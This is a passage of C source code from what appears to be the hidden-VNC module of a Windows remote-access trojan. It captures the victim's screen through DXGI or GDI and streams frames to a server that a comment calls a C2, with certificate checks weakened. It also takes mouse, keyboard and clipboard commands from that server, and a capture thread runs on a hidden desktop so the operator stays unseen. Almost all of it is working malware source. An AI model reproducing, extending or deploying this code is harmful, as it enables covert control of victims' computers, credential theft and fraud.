                        SetClipboardData(CF_TEXT, hMem);
                    }
                }
                CloseClipboard();
            }
            offset += text_len;
            break;
        }
        case 0x06: { /* control */
            if (offset + 2 > len) return;
            uint8_t action = data[offset];
            uint8_t value = data[offset + 1];
            offset += 2;

            if (g_vnc) {
                if (action == 0x01) {
                    g_vnc->quality = value;
                } else if (action == 0x02) {
                    g_vnc->target_fps = value > 0 ? value : 20;
                } else if (action == 0x03) { /* capture method: 0=auto, 1=DXGI, 2=GDI */
                    g_vnc->capture_method = value;
                } else if (action == 0xFF) {
                    InterlockedExchange(&g_vnc->running, 0);
                }
            }
            break;
        }
        default:
            return;
        }
    }
}

/* ── Process input events from server response ────────────────────── */

static void process_input_events(vnc_state_t *vnc, const uint8_t *data, size_t len) {
    /* hVNC uses PostMessage-based input */
    if (vnc->is_hvnc) {
        hvnc_process_input_events(vnc, NULL, data, len);
        return;
    }

    /* Regular VNC uses SendInput */
    if (len < 4) return;

    uint32_t num_events = data[0] | ((uint32_t)data[1] << 8) |
                          ((uint32_t)data[2] << 16) | ((uint32_t)data[3] << 24);
    size_t offset = 4;

    int screen_w = GetSystemMetrics(SM_CXSCREEN);
    int screen_h = GetSystemMetrics(SM_CYSCREEN);
    if (screen_w <= 0 || screen_h <= 0) return;

    for (uint32_t i = 0; i < num_events && offset < len; i++) {
        uint8_t event_type = data[offset++];

        switch (event_type) {
        case 0x01: { /* mouse_move */
            if (offset + 4 > len) return;
            uint16_t x = data[offset] | ((uint16_t)data[offset + 1] << 8);
            uint16_t y = data[offset + 2] | ((uint16_t)data[offset + 3] << 8);
            offset += 4;

            INPUT inp = {0};
            inp.type = INPUT_MOUSE;
            inp.mi.dx = (LONG)((x * 65535) / screen_w);
            inp.mi.dy = (LONG)((y * 65535) / screen_h);
            inp.mi.dwFlags = MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_MOVE;
            SendInput(1, &inp, sizeof(INPUT));
            break;
        }
        case 0x02: { /* mouse_button */
            if (offset + 6 > len) return;
            uint8_t button = data[offset];
            uint8_t action = data[offset + 1];
            uint16_t x = data[offset + 2] | ((uint16_t)data[offset + 3] << 8);
            uint16_t y = data[offset + 4] | ((uint16_t)data[offset + 5] << 8);
            offset += 6;

            /* Move to position first */
            INPUT move_inp = {0};
            move_inp.type = INPUT_MOUSE;
            move_inp.mi.dx = (LONG)((x * 65535) / screen_w);
            move_inp.mi.dy = (LONG)((y * 65535) / screen_h);
            move_inp.mi.dwFlags = MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_MOVE;
            SendInput(1, &move_inp, sizeof(INPUT));

            INPUT inp = {0};
            inp.type = INPUT_MOUSE;
            inp.mi.dx = move_inp.mi.dx;
            inp.mi.dy = move_inp.mi.dy;
            inp.mi.dwFlags = MOUSEEVENTF_ABSOLUTE;

            if (button == 0) { /* left */
                inp.mi.dwFlags |= (action == 1) ? MOUSEEVENTF_LEFTDOWN : MOUSEEVENTF_LEFTUP;
            } else if (button == 1) { /* middle */
                inp.mi.dwFlags |= (action == 1) ? MOUSEEVENTF_MIDDLEDOWN : MOUSEEVENTF_MIDDLEUP;
            } else if (button == 2) { /* right */
                inp.mi.dwFlags |= (action == 1) ? MOUSEEVENTF_RIGHTDOWN : MOUSEEVENTF_RIGHTUP;
            }
            SendInput(1, &inp, sizeof(INPUT));
            break;
        }
        case 0x03: { /* mouse_scroll */
            if (offset + 6 > len) return;
            int16_t delta = (int16_t)(data[offset] | ((uint16_t)data[offset + 1] << 8));
            uint16_t x = data[offset + 2] | ((uint16_t)data[offset + 3] << 8);
            uint16_t y = data[offset + 4] | ((uint16_t)data[offset + 5] << 8);
            offset += 6;

            /* Move to position */
            INPUT move_inp = {0};
            move_inp.type = INPUT_MOUSE;
            move_inp.mi.dx = (LONG)((x * 65535) / screen_w);
            move_inp.mi.dy = (LONG)((y * 65535) / screen_h);
            move_inp.mi.dwFlags = MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_MOVE;
            SendInput(1, &move_inp, sizeof(INPUT));

            INPUT inp = {0};
            inp.type = INPUT_MOUSE;
            inp.mi.dwFlags = MOUSEEVENTF_WHEEL;
            inp.mi.mouseData = (DWORD)delta;
            SendInput(1, &inp, sizeof(INPUT));
            break;
        }
        case 0x04: { /* key */
            if (offset + 7 > len) return;
            uint8_t action = data[offset];
            uint16_t vk = data[offset + 1] | ((uint16_t)data[offset + 2] << 8);
            uint32_t scan = data[offset + 3] | ((uint32_t)data[offset + 4] << 8) |
                           ((uint32_t)data[offset + 5] << 16) | ((uint32_t)data[offset + 6] << 24);
            offset += 7;

            INPUT inp = {0};
            inp.type = INPUT_KEYBOARD;
            inp.ki.wVk = (WORD)vk;
            inp.ki.wScan = (WORD)scan;
            if (action == 0) { /* key up */
                inp.ki.dwFlags = KEYEVENTF_KEYUP;
            }
            SendInput(1, &inp, sizeof(INPUT));
            break;
        }
        case 0x05: { /* clipboard */
            if (offset + 4 > len) return;
            uint32_t text_len = data[offset] | ((uint32_t)data[offset + 1] << 8) |
                               ((uint32_t)data[offset + 2] << 16) | ((uint32_t)data[offset + 3] << 24);
            offset += 4;
            if (offset + text_len > len) return;

            /* Set clipboard text */
            if (OpenClipboard(NULL)) {
                EmptyClipboard();
                HGLOBAL hMem = GlobalAlloc(GMEM_MOVEABLE, text_len + 1);
                if (hMem) {
                    char *pMem = (char *)GlobalLock(hMem);
                    if (pMem) {
                        memcpy(pMem, data + offset, text_len);
                        pMem[text_len] = '\0';
                        GlobalUnlock(hMem);
                        SetClipboardData(CF_TEXT, hMem);
                    }
                }
                CloseClipboard();
            }
            offset += text_len;
            break;
        }
        case 0x06: { /* control */
            if (offset + 2 > len) return;
            uint8_t action = data[offset];
            uint8_t value = data[offset + 1];
            offset += 2;

            if (g_vnc) {
                if (action == 0x01) { /* set quality */
                    g_vnc->quality = value;
                } else if (action == 0x02) { /* set fps */
                    g_vnc->target_fps = value > 0 ? value : 20;
                } else if (action == 0x03) { /* set capture method: 0=auto, 1=DXGI, 2=GDI */
                    g_vnc->capture_method = value;
                } else if (action == 0xFF) { /* stop */
                    InterlockedExchange(&g_vnc->running, 0);
                }
            }
            break;
        }
        default:
            return; /* unknown event — stop parsing */
        }
    }
}

/* ── POST frame to server ─────────────────────────────────────────── */

/* Returns 0 on success, 1 on 410 (stop), -1 on error */
static int vnc_post_frame(vnc_state_t *vnc, const uint8_t *body, size_t body_len,
                          uint8_t **response, size_t *response_len) {
    wchar_t path[] = L"/api/vnc/frame";

    DWORD flags = vnc->use_tls ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = WinHttpOpenRequest(vnc->connect, L"POST", path,
                                           NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!request) {
        VNC_LOG("[POST] WinHttpOpenRequest failed: %lu\n", GetLastError());
        return -1;
    }

    /* Self-signed cert handling: only ignore UNKNOWN_CA and CN_INVALID
       which are necessary for self-signed C2 server certificates.
       CERT_DATE_INVALID and CERT_WRONG_USAGE are NOT ignored to prevent
       accepting expired or misused certificates in MITM scenarios.
       TODO: implement certificate pinning for production use. */
    if (vnc->use_tls) {
        DWORD sec_flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                          SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
        WinHttpSetOption(request, WINHTTP_OPTION_SECURITY_FLAGS,
                        &sec_flags, sizeof(sec_flags));
    }

    WinHttpAddRequestHeaders(request,
        L"Content-Type: application/octet-stream\r\n",
        (ULONG)-1L, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);

    BOOL ok = WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                  (LPVOID)body, (DWORD)body_len,
                                  (DWORD)body_len, 0);
    if (!ok) {
        VNC_LOG("[POST] WinHttpSendRequest failed (%lu bytes): %lu\n",
                (unsigned long)body_len, GetLastError());
        WinHttpCloseHandle(request);
        return -1;
    }

    ok = WinHttpReceiveResponse(request, NULL);
    if (!ok) {
        VNC_LOG("[POST] WinHttpReceiveResponse failed: %lu\n", GetLastError());
        WinHttpCloseHandle(request);
        return -1;
    }

    /* Check status code */
    DWORD status_code = 0;
    DWORD status_size = sizeof(status_code);
    WinHttpQueryHeaders(request,
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        WINHTTP_HEADER_NAME_BY_INDEX, &status_code, &status_size,
        WINHTTP_NO_HEADER_INDEX);

    if (status_code == 410) {
        WinHttpCloseHandle(request);
        return 1; /* stop signal */
    }

    if (status_code == 401) {
        VNC_LOG("[POST] Server returned HTTP 401 — session token invalid, stopping\n");
        WinHttpCloseHandle(request);
        return 1; /* treat as stop signal — session was replaced or expired */
    }

    if (status_code != 200) {
        VNC_LOG("[POST] Server returned HTTP %lu\n", (unsigned long)status_code);
        WinHttpCloseHandle(request);
        return -1;
    }

    /* Read response body */
    size_t total_read = 0;
    size_t buf_cap = 4096;
    uint8_t *buf = (uint8_t *)malloc(buf_cap);
    if (!buf) { WinHttpCloseHandle(request); return -1; }

    DWORD bytes_available, bytes_read;
    while (WinHttpQueryDataAvailable(request, &bytes_available) && bytes_available > 0) {
        if (total_read + bytes_available > buf_cap) {
            buf_cap = (total_read + bytes_available) * 2;
            uint8_t *new_buf = (uint8_t *)realloc(buf, buf_cap);
            if (!new_buf) { free(buf); WinHttpCloseHandle(request); return -1; }
            buf = new_buf;
        }
        if (!WinHttpReadData(request, buf + total_read, bytes_available, &bytes_read)) {
            free(buf);
            WinHttpCloseHandle(request);
            return -1;
        }
        total_read += bytes_read;
    }

    WinHttpCloseHandle(request);
    *response = buf;
    *response_len = total_read;
    return 0;
}

/* ── WebSocket transport ──────────────────────────────────────────── */

/* Attempt WebSocket upgrade via WinHTTP.
 * Returns TRUE on success (vnc->ws_handle is valid), FALSE on failure. */
static BOOL vnc_ws_connect(vnc_state_t *vnc) {
    wchar_t ws_path[512];
    wchar_t token_w[256];
    to_wide(vnc->token, token_w, 256);
    _snwprintf(ws_path, 512, L"/api/vnc/ws?token=%ls", token_w);
    ws_path[511] = L'\0';

    DWORD flags = vnc->use_tls ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = WinHttpOpenRequest(vnc->connect, L"GET", ws_path,
                                           NULL, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!request) {
        VNC_LOG("[WS] WinHttpOpenRequest failed: %lu\n", GetLastError());
        return FALSE;
    }

    if (vnc->use_tls) {
        DWORD sec_flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                          SECURITY_FLAG_IGNORE_CERT_CN_INVALID;
        WinHttpSetOption(request, WINHTTP_OPTION_SECURITY_FLAGS,
                        &sec_flags, sizeof(sec_flags));
    }

    /* Set WebSocket upgrade option */
    BOOL ws_opt = TRUE;
    if (!WinHttpSetOption(request, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, NULL, 0)) {
        VNC_LOG("[WS] WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET failed: %lu\n", GetLastError());
        WinHttpCloseHandle(request);
        return FALSE;
    }

    /* Send the upgrade request */
    if (!WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        VNC_LOG("[WS] WinHttpSendRequest failed: %lu\n", GetLastError());
        WinHttpCloseHandle(request);
        return FALSE;
    }

    if (!WinHttpReceiveResponse(request, NULL)) {
        VNC_LOG("[WS] WinHttpReceiveResponse failed: %lu\n", GetLastError());
        WinHttpCloseHandle(request);
        return FALSE;
    }

    /* Check status is 101 Switching Protocols */
    DWORD status_code = 0;
    DWORD status_size = sizeof(status_code);
    WinHttpQueryHeaders(request,
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        WINHTTP_HEADER_NAME_BY_INDEX, &status_code, &status_size,
        WINHTTP_NO_HEADER_INDEX);

    if (status_code != 101) {
        VNC_LOG("[WS] Upgrade failed, HTTP %lu (expected 101)\n", (unsigned long)status_code);
        WinHttpCloseHandle(request);
        return FALSE;
    }

    /* Complete the WebSocket upgrade */
    vnc->ws_handle = WinHttpWebSocketCompleteUpgrade(request, 0);
    WinHttpCloseHandle(request); /* request handle no longer needed */

    if (!vnc->ws_handle) {
        VNC_LOG("[WS] WinHttpWebSocketCompleteUpgrade failed: %lu\n", GetLastError());
        return FALSE;
    }

    VNC_LOG("[WS] WebSocket connected successfully\n");
    InterlockedExchange(&vnc->ws_connected, 1);
    return TRUE;
}

/* Send a frame via WebSocket: [8:frame_num LE][tiled_payload]
   Uses a persistent grow-only send buffer to avoid malloc/free per frame. */
static int vnc_ws_send_frame(vnc_state_t *vnc, const jpeg_buffer_t *frame_jpeg) {
    if (!vnc->ws_handle || !InterlockedCompareExchange(&vnc->ws_connected, 1, 1))
        return -1;

    size_t msg_len = 8 + frame_jpeg->len;

    /* Grow persistent send buffer if needed (never shrinks) */
    if (msg_len > vnc->ws_send_cap) {
        size_t new_cap = msg_len * 2;
        uint8_t *nb = (uint8_t *)realloc(vnc->ws_send_buf, new_cap);
        if (!nb) return -1;
        vnc->ws_send_buf = nb;
        vnc->ws_send_cap = new_cap;
    }

    uint8_t *msg = vnc->ws_send_buf;

    /* frame_number (u64 LE) */
    uint64_t fn_val = vnc->frame_number++;
    msg[0] = (uint8_t)(fn_val);
    msg[1] = (uint8_t)(fn_val >> 8);
    msg[2] = (uint8_t)(fn_val >> 16);
    msg[3] = (uint8_t)(fn_val >> 24);
    msg[4] = (uint8_t)(fn_val >> 32);
    msg[5] = (uint8_t)(fn_val >> 40);
    msg[6] = (uint8_t)(fn_val >> 48);
    msg[7] = (uint8_t)(fn_val >> 56);

    /* tiled payload */
    memcpy(msg + 8, frame_jpeg->data, frame_jpeg->len);

    DWORD err = WinHttpWebSocketSend(vnc->ws_handle,
        WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE,
        msg, (DWORD)msg_len);

    if (err != ERROR_SUCCESS) {
        VNC_LOG("[WS] WinHttpWebSocketSend failed: %lu\n", err);
        InterlockedExchange(&vnc->ws_connected, 0);
        return -1;
    }
    return 0;
}

/* WebSocket receive thread — receives input events from server.
 * Runs in background, signals ws_input_evt when data arrives. */
static DWORD WINAPI vnc_ws_recv_thread(LPVOID param) {
    vnc_state_t *vnc = (vnc_state_t *)param;
    uint8_t buf[4096];

    VNC_LOG("[WS-recv] Receive thread started\n");

    while (InterlockedCompareExchange(&vnc->ws_connected, 1, 1) &&
           InterlockedCompareExchange(&vnc->running, 1, 1)) {
        DWORD bytes_read = 0;
        WINHTTP_WEB_SOCKET_BUFFER_TYPE buf_type;

        DWORD err = WinHttpWebSocketReceive(vnc->ws_handle,
            buf, sizeof(buf), &bytes_read, &buf_type);

        if (err != ERROR_SUCCESS) {
            if (InterlockedCompareExchange(&vnc->running, 1, 1)) {
                VNC_LOG("[WS-recv] Receive failed: %lu\n", err);
            }
            InterlockedExchange(&vnc->ws_connected, 0);
            break;
        }

        if (buf_type == WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE) {
            VNC_LOG("[WS-recv] Server closed WebSocket\n");
            InterlockedExchange(&vnc->ws_connected, 0);
            break;
        }

        if (bytes_read > 0 && buf_type == WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE) {
            EnterCriticalSection(&vnc->ws_input_lock);
            free(vnc->ws_input_data);
            vnc->ws_input_data = (uint8_t *)malloc(bytes_read);
            if (vnc->ws_input_data) {
                memcpy(vnc->ws_input_data, buf, bytes_read);
                vnc->ws_input_len = bytes_read;
            } else {
                vnc->ws_input_len = 0;
            }
            LeaveCriticalSection(&vnc->ws_input_lock);
            SetEvent(vnc->ws_input_evt);
        }
    }

    VNC_LOG("[WS-recv] Receive thread exiting\n");
    return 0;
}

/* Close WebSocket and clean up recv thread */
static void vnc_ws_close(vnc_state_t *vnc) {
    InterlockedExchange(&vnc->ws_connected, 0);

    if (vnc->ws_handle) {
        WinHttpWebSocketClose(vnc->ws_handle,
            WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS, NULL, 0);
    }

    if (vnc->ws_recv_thread) {
        WaitForSingleObject(vnc->ws_recv_thread, 2000);
        CloseHandle(vnc->ws_recv_thread);
        vnc->ws_recv_thread = NULL;
    }

    if (vnc->ws_handle) {
        WinHttpCloseHandle(vnc->ws_handle);
        vnc->ws_handle = NULL;
    }
}

/* Attempt a single WebSocket reconnection */
static BOOL vnc_ws_reconnect(vnc_state_t *vnc) {
    VNC_LOG("[WS] Attempting reconnection...\n");
    vnc_ws_close(vnc);
    Sleep(500);

    if (!vnc_ws_connect(vnc))
        return FALSE;

    /* Start new receive thread */
    vnc->ws_recv_thread = CreateThread(NULL, 0, vnc_ws_recv_thread, vnc, 0, NULL);
    if (!vnc->ws_recv_thread) {
        vnc_ws_close(vnc);
        return FALSE;
    }
    VNC_LOG("[WS] Reconnected successfully\n");
    return TRUE;
}

/* ── DXGI-accelerated raw pixel capture ──────────────────────────── */

/* Captures using DXGI Desktop Duplication. Falls back to GDI if DXGI
 * isn't available or returns an error.
 * Returns 0 = success, 1 = no change (skip), -1 = DXGI failed (use GDI). */
static int g_dxgi_reinit_tried = 0;

static int capture_raw_pixels_dxgi(vnc_state_t *vnc, tile_grid_t *grid) {
    if (!g_dxgi_ctx) return -1;

    const uint8_t *bgra_data = NULL;
    int pitch = 0, width = 0, height = 0;
    RECT *dirty = NULL;
    int num_dirty = 0;

    /* Zero-copy path: get mapped BGRA pointer directly from GPU staging texture */
    int rc = dxgi_capture_mapped(g_dxgi_ctx, &bgra_data, &pitch,
                                  &width, &height, &dirty, &num_dirty);

    if (rc == 1) {
        /* No change (timeout) — no frame acquired, skip */
        return 1;
    }

    if (rc != 0) {
        /* DXGI error — try reinit once per session, then give up */
        if (!g_dxgi_reinit_tried) {
            VNC_LOG("[DXGI] Capture failed, attempting reinit...\n");
            dxgi_cleanup(g_dxgi_ctx);
            g_dxgi_ctx = dxgi_init();
            g_dxgi_reinit_tried = 1;
            if (g_dxgi_ctx) return -1; /* will retry next frame */
        }
        VNC_LOG("[DXGI] Permanent fallback to GDI\n");
        g_dxgi_ctx = NULL;
        return -1;
    }

    /* Store BGRA pointer for direct tile access (no full-frame copy) */
    grid->bgra_ptr = bgra_data;
    grid->bgra_pitch = pitch;

    /* Resolution change detection */
    if (grid->width != width || grid->height != height) {
        memset(grid->prev, 0, sizeof(grid->prev));
        VNC_LOG("[DXGI-tile] Resolution changed %dx%d -> %dx%d\n",
                grid->width, grid->height, width, height);
    }

    grid->width = width;
    grid->height = height;
    grid->stride = width * 3; /* RGB stride for encode_frame_tiled compatibility */
    int ts = grid->tile_size > 0 ? grid->tile_size : TILE_SIZE;
    grid->cols = (width + ts - 1) / ts;
    grid->rows = (height + ts - 1) / ts;
    if (grid->cols > MAX_TILE_COLS) grid->cols = MAX_TILE_COLS;
    if (grid->rows > MAX_TILE_ROWS) grid->rows = MAX_TILE_ROWS;

    if (!grid->tile_tmp) {
        grid->tile_tmp = (uint8_t *)malloc(ts * ts * 3);
        if (!grid->tile_tmp) {
            dxgi_release_frame(g_dxgi_ctx);
            grid->bgra_ptr = NULL;
            return -1;
        }
    }

    /* Build DXGI dirty tile mask — encode_frame_tiled will skip CRC32
     * for tiles not in this mask, saving ~90% of hashing work. */
    memset(grid->dxgi_dirty, 0, sizeof(grid->dxgi_dirty));
    grid->use_dxgi_dirty = 1;

    if (dirty && num_dirty > 0) {
        for (int d = 0; d < num_dirty; d++) {
            int tc_start = dirty[d].left / ts;
            int tc_end   = (dirty[d].right + ts - 1) / ts;
            int tr_start = dirty[d].top / ts;
            int tr_end   = (dirty[d].bottom + ts - 1) / ts;
            if (tc_end > grid->cols) tc_end = grid->cols;
            if (tr_end > grid->rows) tr_end = grid->rows;
            for (int tr = tr_start; tr < tr_end; tr++) {
                for (int tc = tc_start; tc < tc_end; tc++) {
                    grid->dxgi_dirty[tr * grid->cols + tc] = 1;
                }
            }
        }
    } else {
        /* No dirty info — mark all tiles dirty (fallback) */
        memset(grid->dxgi_dirty, 1, sizeof(grid->dxgi_dirty));
    }

    return 0;
}

/* ── Adaptive tile sizing (VNC only, not hVNC) ─────────────────────
 * Tracks average dirty % over last 8 frames:
 *   avg > 40% → upscale tiles to 256px (better compression during motion)
 *   avg < 20% → downscale tiles to 128px (finer dirty detection when still)
 * On size change: invalidate all CRC32 hashes, recalculate grid dims,
 * reallocate tile_tmp buffer. */
static void adaptive_tile_resize(tile_grid_t *grid) {
    if (grid->dirty_history_count < 4) return; /* need some history first */

    /* Compute average dirty % over the history window */
    int sum = 0;
    int n = grid->dirty_history_count;
    for (int i = 0; i < n; i++)
        sum += grid->dirty_history[i];
    int avg = sum / n;

    int new_ts = grid->tile_size;
    if (avg > 40 && grid->tile_size < 256)
        new_ts = 256;
    else if (avg < 20 && grid->tile_size > 128)
        new_ts = 128;

    if (new_ts == grid->tile_size) return;

    /* Resize: invalidate CRC32 hashes, recalc grid, realloc tile buffer */
    VNC_LOG("[adaptive-tile] Resizing tiles %d -> %d (avg_dirty=%d%%)\n",
            grid->tile_size, new_ts, avg);
    grid->tile_size = new_ts;
    memset(grid->prev, 0, sizeof(grid->prev));
    memset(grid->current, 0, sizeof(grid->current));
    grid->cols = (grid->width + new_ts - 1) / new_ts;
    grid->rows = (grid->height + new_ts - 1) / new_ts;
    if (grid->cols > MAX_TILE_COLS) grid->cols = MAX_TILE_COLS;
    if (grid->rows > MAX_TILE_ROWS) grid->rows = MAX_TILE_ROWS;

    /* Realloc tile_tmp for new tile size */
    free(grid->tile_tmp);
    grid->tile_tmp = (uint8_t *)malloc(new_ts * new_ts * 3);

    /* Reset dirty history after resize to prevent oscillation */
    grid->dirty_history_count = 0;
    grid->dirty_history_idx = 0;
}

/* ── Capture thread for double-buffer pipeline ────────────────────── */

static DWORD WINAPI vnc_capture_thread(LPVOID param) {
    /* param layout: [vnc_state_t*, tile_grid_t*, vnc_pipeline_t*] */
    void **args = (void **)param;
    vnc_state_t *vnc = (vnc_state_t *)args[0];
    tile_grid_t *grid = (tile_grid_t *)args[1];
    vnc_pipeline_t *pipe = (vnc_pipeline_t *)args[2];
    free(args);

    jpeg_buffer_t local_jpeg = {0};
    DWORD idle_backoff = 20;  /* progressive idle sleep: 20→40→80→100ms cap */

    VNC_LOG("[capture-thread] Capture thread started\n");

    while (InterlockedCompareExchange(&pipe->alive, 1, 1) &&
           InterlockedCompareExchange(&vnc->running, 1, 1)) {
        /* Wait for network thread to finish sending the previous frame */
        DWORD wait = WaitForSingleObject(pipe->frame_sent_evt, 500);
        if (!InterlockedCompareExchange(&pipe->alive, 1, 1)) break;
        if (wait == WAIT_TIMEOUT) continue;

        /* Capture raw pixels — try DXGI first, fall back to GDI */
        int cap_rc = capture_raw_pixels_dxgi(vnc, grid);
        if (cap_rc == 1) {
            /* No change (DXGI timeout) — signal sent so we can try again */
            SetEvent(pipe->frame_sent_evt);
            Sleep(5);
            continue;
        }
        if (cap_rc != 0) {
            /* DXGI failed — fall back to GDI (clear BGRA mode) */
            grid->bgra_ptr = NULL;
            if (capture_raw_pixels(vnc, grid) != 0) {
                SetEvent(pipe->frame_sent_evt);
                Sleep(50);
                continue;
            }
        }

        /* Encode (DXGI dirty rects already marked tiles via prev hash mismatch) */
        int dirty = encode_frame_tiled(grid, vnc->quality, &local_jpeg);

        /* Release DXGI mapped frame now that encoding is done */
        if (grid->bgra_ptr) {
            dxgi_release_frame(g_dxgi_ctx);
            grid->bgra_ptr = NULL;
        }

        /* Adaptive tile sizing: adjust 128↔256 based on motion history */
        if (!vnc->is_hvnc)
            adaptive_tile_resize(grid);

        if (dirty < 0) {
            SetEvent(pipe->frame_sent_evt);
            Sleep(50);
            continue;
        }

        /* Idle frame skip: 0 dirty tiles + no input for 200ms → skip & backoff */
        if (dirty == 0 && (GetTickCount() - vnc->last_input_tick) > 200) {
            SetEvent(pipe->frame_sent_evt);
            Sleep(idle_backoff);
            /* Progressive backoff: 20→40→80→100ms cap */
            if (idle_backoff < 100) {
                idle_backoff *= 2;
                if (idle_backoff > 100) idle_backoff = 100;
            }
            continue;
        }
        idle_backoff = 20; /* Reset on dirty frame */

        /* Swap into pipeline buffer */
        EnterCriticalSection(&pipe->lock);
        /* Swap pointers (zero-copy) */
        uint8_t *tmp_data = pipe->frame_buf.data;
        size_t   tmp_cap  = pipe->frame_buf.cap;
        size_t   tmp_len  = pipe->frame_buf.len;
        pipe->frame_buf.data = local_jpeg.data;
        pipe->frame_buf.cap  = local_jpeg.cap;
        pipe->frame_buf.len  = local_jpeg.len;
        pipe->width = grid->width;
        pipe->height = grid->height;
        local_jpeg.data = tmp_data;
        local_jpeg.cap  = tmp_cap;
        local_jpeg.len  = tmp_len;
        LeaveCriticalSection(&pipe->lock);

        SetEvent(pipe->frame_ready_evt);
    }

    free(local_jpeg.data);
    VNC_LOG("[capture-thread] Capture thread exiting\n");
    return 0;
}

/* ── hVNC capture thread (runs on hidden desktop) ─────────────────── */

/* Continuous pipeline capture thread: switches to the hidden desktop once,
   then runs a continuous capture→encode→swap loop.  The main VNC thread
   (on the default desktop) grabs completed frames from the pipeline buffer.
   Input is processed every iteration (~60Hz via 16ms wait). */
static DWORD WINAPI hvnc_capture_thread(LPVOID param) {
    hvnc_capture_ctx_t *ctx = (hvnc_capture_ctx_t *)param;

    /* Make this thread Per-Monitor DPI-aware */
    {
        typedef void* DPI_AWARENESS_CONTEXT_T;
        typedef DPI_AWARENESS_CONTEXT_T (WINAPI *SetThreadDpiAwarenessContext_t)(DPI_AWARENESS_CONTEXT_T);
        HMODULE user32 = GetModuleHandleA("user32.dll");
        if (user32) {
            SetThreadDpiAwarenessContext_t fn = (SetThreadDpiAwarenessContext_t)
                GetProcAddress(user32, "SetThreadDpiAwarenessContext");
            if (fn) {
                DPI_AWARENESS_CONTEXT_T ctx_dpi = fn((DPI_AWARENESS_CONTEXT_T)(intptr_t)-4);
                VNC_LOG("[hVNC-cap] SetThreadDpiAwarenessContext -> %p\n", ctx_dpi);
            }
        }
    }

    if (!SetThreadDesktop(ctx->desktop)) {
        VNC_LOG("[hVNC-cap] SetThreadDesktop failed: %lu\n", GetLastError());
        InterlockedExchange(&ctx->alive, 0);
        SetEvent(ctx->frame_ready_evt); /* unblock main thread */
        return 1;
    }
    VNC_LOG("[hVNC-cap] Capture thread bound to hidden desktop\n");

    VNC_LOG("[hVNC-cap] SM_CXSCREEN=%d SM_CYSCREEN=%d\n",
            GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN));

    DWORD last_maximize_tick = 0;
    int taskbar_fixed = 0;
    DWORD hvnc_idle_backoff = 20;  /* progressive idle sleep: 20→40→80→100ms cap */

    while (InterlockedCompareExchange(&ctx->alive, 1, 1)) {
        /* Wait 16ms for main thread to finish sending — gives ~60Hz input
           processing rate regardless of frame capture cadence */
        DWORD wait = WaitForSingleObject(ctx->frame_sent_evt, 16);
        if (!InterlockedCompareExchange(&ctx->alive, 1, 1)) break;

        /* ── Always process queued input events ───────────────────── */
        /* Check both the main-thread relay AND the WS recv thread directly.
           This eliminates the 1-frame delay where input waited for the main
           thread to finish sending before being relayed to us. */
        int had_input = 0;

        /* Path 1: Input already transferred by main thread */
        EnterCriticalSection(&ctx->input_lock);
        if (ctx->input_data && ctx->input_len > 0) {
            hvnc_process_input_events(ctx->vnc, &ctx->grid, ctx->input_data, ctx->input_len);
            free(ctx->input_data);
            ctx->input_data = NULL;
            ctx->input_len = 0;
            had_input = 1;
        }
        LeaveCriticalSection(&ctx->input_lock);

        /* Path 2: Grab directly from WS recv thread (skip main thread relay) */
        if (ctx->vnc->use_websocket &&
            WaitForSingleObject(ctx->vnc->ws_input_evt, 0) == WAIT_OBJECT_0) {
            EnterCriticalSection(&ctx->vnc->ws_input_lock);
            if (ctx->vnc->ws_input_data && ctx->vnc->ws_input_len > 0) {
                hvnc_process_input_events(ctx->vnc, &ctx->grid,
                                          ctx->vnc->ws_input_data, ctx->vnc->ws_input_len);
                free(ctx->vnc->ws_input_data);
                ctx->vnc->ws_input_data = NULL;
                ctx->vnc->ws_input_len = 0;
                had_input = 1;
            }
            LeaveCriticalSection(&ctx->vnc->ws_input_lock);
        }

        if (had_input) {
            /* Reset cursor to arrow after all input to suppress
               "app starting" spinning circles on hidden desktop */
            hvnc_reset_cursor();
        }

        /* ── Periodic maintenance: maximize sweep + taskbar fix ──── */
        {
            DWORD now = GetTickCount();
            if (now - last_maximize_tick > 3000) {
                last_maximize_tick = now;

                /* Fix taskbar position to bottom — retry until it sticks.
                   Windows 11 XAML taskbar often resets position. */
                if (!taskbar_fixed) {
                    int sw = GetSystemMetrics(SM_CXSCREEN);
                    int sh = GetSystemMetrics(SM_CYSCREEN);
                    if (sw > 0 && sh > 0) {
                        if (hvnc_fix_taskbar_position(sw, sh)) {
                            taskbar_fixed = 1;
                        }
                        /* Keep retrying — don't set taskbar_fixed until it works */
                    }
                }

                HWND hw = GetTopWindow(NULL);
                while (hw) {
                    if (IsWindowVisible(hw) && !IsZoomed(hw)) {
                        RECT wr;
                        GetWindowRect(hw, &wr);
                        int ww = wr.right - wr.left;
                        int wh = wr.bottom - wr.top;
                        if (ww > 200 && wh > 200) {
                            char cls[128] = {0};
                            GetClassNameA(hw, cls, sizeof(cls));
                            if (strcmp(cls, "Progman") != 0 &&
                                strcmp(cls, "Shell_TrayWnd") != 0 &&
                                strcmp(cls, "UAC Input Indicator") != 0 &&
                                strcmp(cls, "UAC_InputIndicatorOverlayWnd") != 0) {
